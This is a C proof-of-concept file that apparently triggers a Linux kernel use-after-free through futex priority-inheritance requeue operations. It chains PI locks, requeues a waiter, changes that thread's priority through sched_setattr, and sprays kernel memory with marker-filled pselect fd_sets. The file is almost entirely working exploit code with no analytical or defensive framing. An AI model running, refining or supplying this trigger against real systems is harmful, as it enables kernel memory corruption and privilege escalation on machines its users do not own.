/* uaf2_test.c — 双锁循环触发 CVE */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <time.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <sys/select.h>
#include <linux/futex.h>
#include <pthread.h>

static uint32_t *f_wait, *f_target, *f_chain;
static volatile int w_tid = 0, w_done = 0, w_stop = 0, waiter_ready = 0, owner_started = 0;

static long fop(uint32_t *u, int op, uint32_t v, void *to, uint32_t *u2, uint32_t v3) {
  return syscall(__NR_futex, u, op, v, to, u2, v3);
}
static long sattr(int tid, int nice) {
  struct { uint32_t size, policy; uint64_t flags; int32_t nice; uint32_t prio; uint64_t a,b,c,d; } at;
  memset(&at, 0, sizeof at); at.size = sizeof at; at.policy = 3; at.nice = nice;
  return syscall(__NR_sched_setattr, tid, &at, 0);
}

static void *waiter(void *x) {
  (void)x;
  w_tid = (int)syscall(__NR_gettid);
  long lc = fop(f_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  printf("waiter lock chain ret=%ld errno=%d tid=%d\n", lc, errno, w_tid);
  __atomic_store_n(&waiter_ready, 1, __ATOMIC_RELEASE);
  while (!__atomic_load_n(&owner_started, __ATOMIC_ACQUIRE)) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts); ts.tv_sec += 2;
  long r = fop(f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &ts, f_target, 0);
  printf("waiter wait ret=%ld errno=%d\n", r, errno);
  __atomic_store_n(&w_done, 1, __ATOMIC_RELEASE);
  fd_set in, out, ex;
  FD_ZERO(&in); FD_ZERO(&out); FD_ZERO(&ex);
  ((unsigned long*)&in)[0] = 0x4141414141414141UL;
  ((unsigned long*)&ex)[0] = 0x4242424242424242UL;
  ((unsigned long*)&ex)[1] = 0x4343434343434343UL;
  struct timespec tv; tv.tv_sec = 0; tv.tv_nsec = 200000;
  while (!__atomic_load_n(&w_stop, __ATOMIC_RELAXED)) {
    pselect(320, &in, &out, &ex, &tv, NULL);
  }
  return NULL;
}

static void *owner(void *x) {
  (void)x;
  long lch = fop(f_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  printf("owner lock chain ret=%ld errno=%d\n", lch, errno);
  return NULL;
}

static void *requeuer(void *x) {
  (void)x;
  printf("before requeue: target_val=%u wait_val=%u\n", *f_target, *f_wait);
  long r = fop(f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void*)1, f_target, 0);
  printf("requeue ret=%ld errno=%d target_after=%u wait_after=%u\n", r, errno, *f_target, *f_wait);
  return NULL;
}

int main(void) {
  f_target = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  f_wait   = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  f_chain  = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  *f_target = 0; *f_wait = 0; *f_chain = 0;
  long lt = fop(f_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  printf("main lock target ret=%ld errno=%d target=%p wait=%p chain=%p\n", lt, errno, (void*)f_target, (void*)f_wait, (void*)f_chain);
  printf("target_val=%u wait_val=%u chain_val=%u\n", *f_target, *f_wait, *f_chain);
  pthread_t tw, to, tr;
  pthread_create(&tw, NULL, waiter, NULL);
  while (!__atomic_load_n(&waiter_ready, __ATOMIC_ACQUIRE)) usleep(1000);
  pthread_create(&to, NULL, owner, NULL);
  usleep(10000);
  __atomic_store_n(&owner_started, 1, __ATOMIC_RELEASE);
  usleep(150000);
  pthread_create(&tr, NULL, requeuer, NULL);
  for (int i = 0; i < 500 && !__atomic_load_n(&w_done, __ATOMIC_ACQUIRE); i++) usleep(1000);
  printf("waiter done=%d\n", __atomic_load_n(&w_done, __ATOMIC_ACQUIRE));
  for (int i = 0; i < 6; i++) {
    long s = sattr(w_tid, -5 - i);
    printf("sattr[%d] ret=%ld errno=%d\n", i, s, errno);
    usleep(1000);
  }
  __atomic_store_n(&w_stop, 1, __ATOMIC_RELEASE);
  return 0;
}
